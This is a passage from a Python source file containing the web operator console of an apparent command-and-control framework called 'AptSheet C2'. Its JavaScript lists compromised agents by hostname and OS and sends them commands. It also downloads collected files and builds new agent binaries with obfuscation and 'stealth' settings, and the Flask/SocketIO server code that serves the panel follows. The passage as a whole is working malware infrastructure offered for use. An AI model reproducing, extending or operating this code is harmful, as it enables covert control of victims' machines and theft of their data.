                    terminalInput.value = '';
                }
            }
        });

        function handleCommand(command) {
            // Display command
            const prompt = currentAgent ? `aptsheet (${currentAgent.hostname}) >` : 'aptsheet >';
            addTerminalLine(prompt, command, 'command');

            // Send to server
            socket.emit('terminal_command', { command });
        }

        // Terminal output handling
        socket.on('terminal_output', (data) => {
            const type = data.type;
            const content = data.content;

            if (type === 'clear') {
                document.getElementById('terminalOutput').innerHTML = '';
            } else if (type === 'help') {
                addTerminalHTML(content);
            } else if (type === 'agents') {
                displayAgentsList(content);
            } else if (type === 'agent_selected') {
                currentAgent = content;
                updatePrompt();
                displayAgentInfo(content, 'selected');
            } else if (type === 'agent_info') {
                displayAgentInfo(content.agent, 'info', content.tasks);
            } else if (type === 'stats') {
                displayStats(content);
            } else if (type === 'task_created') {
                addTerminalLine('✅', `Task created: ${content.task_id}`, 'success');
                addTerminalLine('⏳', 'Waiting for execution...', 'warning');
                addActiveTask(content.task_id, content.command, content.args);
            } else if (type === 'info') {
                addTerminalLine('ℹ️', content, 'success');
            } else if (type === 'error') {
                addTerminalLine('❌', content, 'error');
            }

            scrollTerminalToBottom();
        });

        // Task monitoring
        socket.on('task_monitor_start', (data) => {
            const taskId = data.task_id;
            startTaskPolling(taskId);
        });

        socket.on('task_result', (data) => {
            const taskId = data.task_id;
            const status = data.status;
            const result = data.result;

            if (status === 'completed') {
                addTerminalLine('✅', 'Task completed!', 'success');
                if (result && result !== 'Task completed successfully') {
                    addTerminalResult(result);
                }
                removeActiveTask(taskId);
            } else if (status === 'failed') {
                addTerminalLine('❌', `Task failed: ${result}`, 'error');
                removeActiveTask(taskId);
            }

            scrollTerminalToBottom();
        });

        function startTaskPolling(taskId) {
            activeTasks[taskId] = setInterval(() => {
                socket.emit('task_status_poll', { task_id: taskId });
            }, 3000);
        }

        function addActiveTask(taskId, command, args) {
            const monitor = document.getElementById('taskMonitor');
            const content = document.getElementById('taskMonitorContent');
            monitor.style.display = 'block';

            const taskItem = document.createElement('div');
            taskItem.className = 'task-item pending';
            taskItem.id = `task-${taskId}`;
            taskItem.textContent = `${taskId.substring(0, 12)}... | ${command} ${args}`;

            content.appendChild(taskItem);
        }

        function removeActiveTask(taskId) {
            if (activeTasks[taskId]) {
                clearInterval(activeTasks[taskId]);
                delete activeTasks[taskId];
            }

            const taskItem = document.getElementById(`task-${taskId}`);
            if (taskItem) {
                taskItem.remove();
            }

            if (Object.keys(activeTasks).length === 0) {
                document.getElementById('taskMonitor').style.display = 'none';
            }
        }

        function addTerminalLine(prefix, text, type = 'normal') {
            const output = document.getElementById('terminalOutput');
            const line = document.createElement('div');
            line.className = 'terminal-line';

            let color = '#e0e0e0';
            if (type === 'command') color = '#fff';
            else if (type === 'error') color = '#ff4444';
            else if (type === 'success') color = '#00ff00';
            else if (type === 'warning') color = '#ffaa00';

            if (type === 'command') {
                line.innerHTML = `<span class="terminal-prompt">${prefix}</span> <span class="terminal-command">${escapeHtml(text)}</span>`;
            } else {
                line.innerHTML = `<span style="color: ${color}">${prefix} ${escapeHtml(text)}</span>`;
            }

            output.appendChild(line);
        }

        function addTerminalHTML(html) {
            const output = document.getElementById('terminalOutput');
            const line = document.createElement('div');
            line.className = 'terminal-line';
            line.innerHTML = html;
            output.appendChild(line);
        }

        function addTerminalResult(result) {
            const output = document.getElementById('terminalOutput');
            const resultDiv = document.createElement('div');
            resultDiv.className = 'terminal-result';
            resultDiv.textContent = result;
            output.appendChild(resultDiv);
        }

        function updatePrompt() {
            const prompt = document.getElementById('terminalPrompt');
            if (currentAgent) {
                prompt.innerHTML = `aptsheet (<span style="color: #00ff00;">${currentAgent.hostname}</span>) &gt;`;
            } else {
                prompt.textContent = 'aptsheet >';
            }
        }

        function scrollTerminalToBottom() {
            const output = document.getElementById('terminalOutput');
            output.scrollTop = output.scrollHeight;
        }

        function escapeHtml(text) {
            const div = document.createElement('div');
            div.textContent = text;
            return div.innerHTML;
        }

        // Display helpers
        function displayAgentsList(agents) {
            if (agents.length === 0) {
                addTerminalLine('ℹ️', 'No agents registered', 'warning');
                return;
            }

            addTerminalHTML('<div style="margin: 10px 0;"><span style="color: #00ff00; font-weight: bold;">═══════════════════════════════════════════════════════════════════</span></div>');
            addTerminalHTML(`<div style="color: #00ffff; font-weight: bold; margin-bottom: 10px;">  🛰️ REGISTERED AGENTS (${agents.length})</div>`);
            addTerminalHTML('<div style="color: #00ff00; font-weight: bold;">═══════════════════════════════════════════════════════════════════</div>');

            agents.forEach(agent => {
                const status = agent.status === 'active' ? '💚' : '⏳';
                addTerminalHTML(`
                    <div style="margin: 8px 0; padding: 8px; background: #1a1a1a; border-left: 3px solid #00ff00;">
                        <div><span style="color: #00ff00;">${agent.agent_id.substring(0, 8)}</span> ${status} ${agent.hostname}</div>
                        <div style="color: #888; font-size: 12px; margin-top: 4px;">${agent.os_info}</div>
                    </div>
                `);
            });

            addTerminalHTML('<div style="margin: 10px 0;"><span style="color: #00ff00; font-weight: bold;">═══════════════════════════════════════════════════════════════════</span></div>');
        }

        function displayAgentInfo(agent, mode, tasks = []) {
            addTerminalHTML('<div style="margin: 10px 0;"><span style="color: #00ff00; font-weight: bold;">═══════════════════════════════════════════════════════════════════</span></div>');

            if (mode === 'selected') {
                addTerminalHTML('<div style="color: #00ff00; font-weight: bold;">🎯 Agent Selected!</div>');
            } else {
                addTerminalHTML('<div style="color: #00ffff; font-weight: bold;">📊 Agent Information</div>');
            }

            addTerminalHTML(`
                <div style="margin: 10px 0; padding: 10px; background: #1a1a1a;">
                    <div style="margin: 5px 0;"><span style="color: #888;">💻 ID:</span> <span style="color: #00ff00;">${agent.agent_id}</span></div>
                    <div style="margin: 5px 0;"><span style="color: #888;">⚙️ Hostname:</span> ${agent.hostname}</div>
                    <div style="margin: 5px 0;"><span style="color: #888;">🛡️ OS:</span> ${agent.os_info}</div>
                    <div style="margin: 5px 0;"><span style="color: #888;">💚 Status:</span> ${agent.status}</div>
                    <div style="margin: 5px 0;"><span style="color: #888;">⏰ Last Seen:</span> ${agent.last_seen}</div>
                </div>
            `);

            if (tasks && tasks.length > 0) {
                addTerminalHTML(`<div style="color: #ffaa00; margin-top: 10px;">📋 Recent Tasks (${tasks.length}):</div>`);
                tasks.slice(0, 5).forEach(task => {
                    const statusColor = task.status === 'completed' ? '#00ff00' : task.status === 'failed' ? '#ff4444' : '#ffaa00';
                    addTerminalHTML(`
                        <div style="margin: 5px 0; padding: 5px; background: #1a1a1a; font-size: 12px;">
                            <span style="color: ${statusColor};">${task.status}</span> | ${task.command} ${task.args || ''}
                        </div>
                    `);
                });
            }

            addTerminalHTML('<div style="margin: 10px 0;"><span style="color: #00ff00; font-weight: bold;">═══════════════════════════════════════════════════════════════════</span></div>');
        }

        function displayStats(stats) {
            addTerminalHTML('<div style="margin: 10px 0;"><span style="color: #00ff00; font-weight: bold;">═══════════════════════════════════════════════════════════════════</span></div>');
            addTerminalHTML('<div style="color: #00ffff; font-weight: bold; margin-bottom: 10px;">  📊 SERVER STATISTICS</div>');
            addTerminalHTML('<div style="color: #00ff00; font-weight: bold;">═══════════════════════════════════════════════════════════════════</div>');

            addTerminalHTML(`
                <div style="margin: 10px 0; padding: 10px; background: #1a1a1a;">
                    <div style="margin: 5px 0;"><span style="color: #888;">💚 Active Agents:</span> <span style="color: #00ff00;">${stats.active_agents || 0}</span></div>
                    <div style="margin: 5px 0;"><span style="color: #888;">👻 Total Agents:</span> ${stats.total_agents || 0}</div>
                    <div style="margin: 5px 0;"><span style="color: #888;">⚡ Total Tasks:</span> ${stats.total_tasks || 0}</div>
                    <div style="margin: 5px 0;"><span style="color: #888;">✅ Completed:</span> ${stats.completed_tasks || 0}</div>
                    <div style="margin: 5px 0;"><span style="color: #888;">🛰️ API Calls:</span> ${stats.api_calls_today || 0}</div>
                </div>
            `);

            addTerminalHTML('<div style="margin: 10px 0;"><span style="color: #00ff00; font-weight: bold;">═══════════════════════════════════════════════════════════════════</span></div>');
        }

        // Tab switching
        function switchTab(tabName, evt) {
            document.querySelectorAll('.terminal-tab').forEach(btn => btn.classList.remove('active'));
            if (evt && evt.target) evt.target.classList.add('active');

            document.querySelectorAll('.tab-content').forEach(tab => tab.classList.remove('active'));
            document.getElementById(`${tabName}-tab`).classList.add('active');

            if (tabName === 'dashboard') loadDashboardData();
            else if (tabName === 'tasks') loadTasksData();
            else if (tabName === 'files') loadFilesData();
        }

        // ── Builder ──────────────────────────────────────────────────
        let _buildPollTimer = null;

        function startBuild() {
            const masterSheet = document.getElementById('buildMasterSheet').value.trim();
            const name = document.getElementById('buildName').value.trim() || 'agent';
            const platform = document.getElementById('buildPlatform').value;
            const obfuscation = parseInt(document.getElementById('buildObfuscation').value);
            const stealth = document.getElementById('buildStealth').checked;
            const metadata = document.getElementById('buildMetadata').value;

            if (!masterSheet) {
                alert('Master Sheet ID is required');
                return;
            }

            document.getElementById('buildBtn').disabled = true;
            document.getElementById('buildBtn').textContent = '⏳ Building...';
            document.getElementById('buildOutputCard').style.display = 'block';
            document.getElementById('buildLog').textContent = '';
            document.getElementById('buildOutputFile').innerHTML = '';

            const badge = document.getElementById('buildStatusBadge');
            badge.textContent = 'Running';
            badge.style.background = '#ffaa00';
            badge.style.color = '#000';

            fetch('/api/build', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({master_sheet: masterSheet, name, platform, obfuscation, stealth, metadata_template: metadata})
            })
            .then(r => r.json())
            .then(data => {
                if (!data.success) {
                    showBuildError(data.error);
                    return;
                }
                const buildId = data.build_id;
                document.getElementById('buildJobId').textContent = `Build: ${buildId}`;
                if (_buildPollTimer) clearInterval(_buildPollTimer);
                _buildPollTimer = setInterval(() => pollBuildStatus(buildId), 1500);
            })
            .catch(err => showBuildError(String(err)));
        }

        function pollBuildStatus(buildId) {
            fetch(`/api/build/status/${buildId}`)
                .then(r => r.json())
                .then(data => {
                    if (!data.success) return;
                    const log = document.getElementById('buildLog');
                    log.textContent = (data.log || []).join('\\n');
                    log.scrollTop = log.scrollHeight;

                    if (data.status !== 'running') {
                        clearInterval(_buildPollTimer);
                        _buildPollTimer = null;
                        document.getElementById('buildBtn').disabled = false;
                        document.getElementById('buildBtn').textContent = '🔨 Build Agent';

                        const badge = document.getElementById('buildStatusBadge');
                        if (data.status === 'completed') {
                            badge.textContent = '✅ Completed';
                            badge.style.background = '#00ff00';
                            badge.style.color = '#000';
                            if (data.output_file) {
                                document.getElementById('buildOutputFile').innerHTML =
                                    `<a href="/api/build/download/${data.output_file}" style="color:#00ff00; font-weight:600;" download>⬇ Download ${data.output_file}</a>`;
                            }
                        } else {
                            badge.textContent = '❌ Failed';
                            badge.style.background = '#ff4444';
                            badge.style.color = '#fff';
                        }
                    }
                });
        }

        function showBuildError(msg) {
            document.getElementById('buildBtn').disabled = false;
            document.getElementById('buildBtn').textContent = '🔨 Build Agent';
            const badge = document.getElementById('buildStatusBadge');
            badge.textContent = '❌ Error';
            badge.style.background = '#ff4444';
            badge.style.color = '#fff';
            document.getElementById('buildLog').textContent = msg;
        }

        // Load sidebar agents
        function loadSidebarAgents() {
            fetch('/api/agents')
                .then(r => r.json())
                .then(data => {
                    if (data.success) {
                        const list = document.getElementById('agentList');
                        if (data.agents.length === 0) {
                            list.innerHTML = '<div style="color: #888; font-size: 12px; text-align: center; padding: 20px;">No agents</div>';
                        } else {
                            list.innerHTML = data.agents.map(agent => `
                                <div class="agent-item" onclick="selectAgent('${agent.agent_id}')">
                                    <div class="agent-id">${agent.agent_id.substring(0, 8)}</div>
                                    <div class="agent-hostname">
                                        <span class="agent-status ${agent.status}"></span>
                                        ${agent.hostname}
                                    </div>
                                    <div class="agent-os">${agent.os_info}</div>
                                </div>
                            `).join('');
                        }
                    }
                });
        }

        function selectAgent(agentId) {
            handleCommand(`use ${agentId}`);
        }

        // Load header stats
        function loadHeaderStats() {
            fetch('/api/stats')
                .then(r => r.json())
                .then(data => {
                    if (data.success) {
                        document.getElementById('headerAgentCount').textContent = data.stats.total_agents || 0;
                        document.getElementById('headerTaskCount').textContent = data.stats.total_tasks || 0;
                        document.getElementById('headerApiCount').textContent = data.stats.api_calls_today || 0;
                    }
                });
        }

        // Load dashboard data
        function loadDashboardData() {
            fetch('/api/stats')
                .then(r => r.json())
                .then(data => {
                    if (data.success) {
                        document.getElementById('statTotalAgents').textContent = data.stats.total_agents || 0;
                        document.getElementById('statActiveAgents').textContent = data.stats.active_agents || 0;
                        document.getElementById('statTotalTasks').textContent = data.stats.total_tasks || 0;
                        document.getElementById('statApiCalls').textContent = data.stats.api_calls_today || 0;
                    }
                });
        }

        // Load tasks data
        function loadTasksData() {
            fetch('/api/tasks')
                .then(r => r.json())
                .then(data => {
                    if (data.success) {
                        const tbody = document.getElementById('tasksTableBody');
                        if (data.tasks.length === 0) {
                            tbody.innerHTML = '<tr><td colspan="5" style="text-align: center; color: #888;">No tasks</td></tr>';
                        } else {
                            tbody.innerHTML = data.tasks.map(task => {
                                const statusColor = task.status === 'completed' ? '#00ff00' : task.status === 'failed' ? '#ff4444' : '#ffaa00';
                                return `
                                    <tr>
                                        <td style="font-family: 'JetBrains Mono', monospace; font-size: 11px;">${task.task_id.substring(0, 16)}...</td>
                                        <td>${task.agent_id ? task.agent_id.substring(0, 8) : 'N/A'}</td>
                                        <td>${task.command} ${task.args || ''}</td>
                                        <td style="color: ${statusColor}; font-weight: 600;">${task.status}</td>
                                        <td style="font-size: 11px;">${task.created}</td>
                                    </tr>
                                `;
                            }).join('');
                        }
                    }
                });
        }

        // Load files data
        function loadFilesData() {
            fetch('/api/files')
                .then(r => r.json())
                .then(data => {
                    if (data.success) {
                        const tbody = document.getElementById('filesTableBody');
                        if (data.files.length === 0) {
                            tbody.innerHTML = '<tr><td colspan="4" style="text-align: center; color: #888;">No files</td></tr>';
                        } else {
                            tbody.innerHTML = data.files.map(file => `
                                <tr>
                                    <td style="font-family: 'JetBrains Mono', monospace; font-size: 12px;">${file.filename}</td>
                                    <td>${file.size_human}</td>
                                    <td style="font-size: 11px;">${new Date(file.modified * 1000).toLocaleString()}</td>
                                    <td>
                                        <button class="btn btn-secondary" onclick="downloadFile('${file.filename}')">Download</button>
                                    </td>
                                </tr>
                            `).join('');
                        }
                    }
                });
        }

        function downloadFile(filename) {
            window.location.href = `/api/files/${filename}`;
        }

        // Auto-refresh
        setInterval(() => {
            loadSidebarAgents();
            loadHeaderStats();
        }, 10000);

        // Initial load
        loadSidebarAgents();
        loadHeaderStats();
    </script>
</body>
</html>'''


def main():
    """Run the web UI"""
    if not FLASK_AVAILABLE:
        return

    print("=" * 70)
    print("    AptSheet C2 - Web Terminal v2.0")
    print("=" * 70)

    # Create templates
    create_templates()

    print(f"\n[*] Master Sheet ID: {MASTER_SHEET_ID}")
    print(f"[*] Starting web server on http://0.0.0.0:5000")
    print(f"\n[+] Web Terminal: http://127.0.0.1:5000")
    print(f"[+] Features:")
    print(f"    - Interactive terminal CLI (same as shell)")
    print(f"    - Real-time updates via WebSockets")
    print(f"    - Dashboard with statistics")
    print(f"    - Task monitoring")
    print(f"    - File browser")

    print(f"\n⚠️  WARNING: This is a development server")
    print(f"   For production, use: gunicorn -k geventwebsocket.gunicorn.workers.GeventWebSocketWorker -w 1 server.web_ui_v2:app\n")

    socketio.run(app, host='0.0.0.0', port=5000, debug=False)


if __name__ == '__main__':
    main()
